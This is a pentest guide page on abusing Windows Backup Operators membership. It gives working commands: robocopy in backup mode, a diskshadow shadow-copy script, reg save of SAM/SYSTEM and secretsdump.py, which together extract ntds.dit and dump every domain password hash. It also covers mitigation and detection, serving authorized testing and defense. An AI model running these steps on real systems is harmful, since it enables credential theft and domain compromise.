[Home](../README.md) / [Windows privilege escalation](README.md) / Windows: Privileged groups

# Backup Operators

| Reference | Details |
|---|---|
| **Summary** | Group members can read every file, whatever its permissions. |
| **Impact** | On a domain controller, disclosure of all domain password hashes. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | diskshadow, robocopy, secretsdump.py |
| **Remediation** | Keep the group empty and use a dedicated backup account. |
| **Practice** | 4 step-by-step tests |

**On this page:** [What it is](#what-it-is) · [Why it works](#why-it-works) · [Commands explained](#commands-explained) · [Tests](#tests) · [Reading the results](#reading-the-results) · [Mitigation](#mitigation)

## What it is

The group holds `SeBackupPrivilege` and `SeRestorePrivilege`. These ignore file permissions so that backups work. Members can also log on to domain controllers.

## Why it works

Backup software must read files that its account could not normally open. A program can therefore open a file with the flag `FILE_FLAG_BACKUP_SEMANTICS`. With `SeBackupPrivilege`, Windows then skips the read check, even if the DACL contains an explicit deny.

A normal `copy` or `type` still fails, because those commands do not set the flag. This is why a special tool or `robocopy /B` is needed.

## Commands explained

| Command | Meaning |
|---|---|
| `robocopy /B` | Copy in backup mode. It is part of Windows |
| `Copy-FileSeBackupPrivilege` | The same action from a PowerShell module |
| `diskshadow /s FILE` | Create a shadow copy from a script file |
| `expose %cdrive% E:` | Show the shadow copy as drive `E:` |
| `reg save HKLM\SYSTEM FILE` | Save the hive that holds the boot key |

`ntds.dit` is the Active Directory database. Its secrets are encrypted with a key that is protected by the boot key in the `SYSTEM` hive. Both files are needed.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Copy a protected file</b></summary>

**Goal:** Prove that file permissions are ignored.

**Method:** Copy the file in backup mode.

**Steps**

1. Open an elevated terminal and confirm the privilege with `whoami /priv`.
2. Copy an agreed file:

```cmd
robocopy /B C:\Protected C:\Test file.txt
```

</details>

<details>
<summary><b>Test 2: Copy the domain database</b></summary>

**Goal:** Show the impact on a domain controller.

**Method:** Create a shadow copy, because `ntds.dit` is locked while Windows runs.

**Steps**

1. Get written approval. The file holds every password hash of the domain.
2. Create `shadow.txt` with Windows line endings:

```
set context persistent nowriters
set metadata C:\Windows\Temp\meta.cab
add volume C: alias cdrive
create
expose %cdrive% E:
```

3. Create the copy and take the files:

```cmd
diskshadow /s shadow.txt
robocopy /B E:\Windows\NTDS C:\Test ntds.dit
reg save HKLM\SYSTEM C:\Test\SYSTEM
```

4. Read the hashes offline on an isolated machine:

```bash
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```

5. Remove the shadow copy and all copied files:

```cmd
diskshadow
delete shadows exposed E:
```

</details>

<details>
<summary><b>Test 3: Copy the local password hives</b></summary>

**Goal:** Show the impact on a host that is not a domain controller.

**Method:** Save the registry hives and read them offline.

**Steps**

1. Get approval, then save both hives from an elevated terminal:

```cmd
reg save HKLM\SAM C:\Test\SAM
reg save HKLM\SYSTEM C:\Test\SYSTEM
```

2. Read them on an isolated machine:

```bash
secretsdump.py -sam SAM -system SYSTEM LOCAL
```

3. Delete both copies.

</details>

## Reading the results

Each line has the form `user:RID:LM hash:NT hash:::`.

| Part | Meaning |
|---|---|
| RID `500` | The built-in administrator |
| RID `502` | `krbtgt`, only in a domain database |
| LM hash `aad3b435b51404eeaad3b435b51404ee` | Empty. LM hashes are not stored |
| NT hash `31d6cfe0d16ae931b73c59d7e0c089c0` | Empty password, or a disabled account |

<details>
<summary><b>Test 4: Copy a file with the SeBackupPrivilege module</b></summary>

**Goal:** Use the privilege from PowerShell when robocopy is not suitable.

**Method:** The module switches the privilege on and copies the file with the backup flag.

**Steps**

1. Load both files in an elevated terminal:

```powershell
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Switch on the privilege and check it:

```powershell
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Copy an agreed file:

```powershell
Copy-FileSeBackupPrivilege C:\Protected\file.txt C:\Test\file.txt
```

4. Delete the copy after the test.

</details>

## Mitigation

- Keep the group empty and review it often.
- Use a separate backup account that cannot log on interactively.
- Alert on `diskshadow`, `vssadmin` and access to `ntds.dit`.

---

Previous: [Windows built-in groups](10-built-in-groups.md) | Next: [Event Log Readers](12-event-log-readers.md)
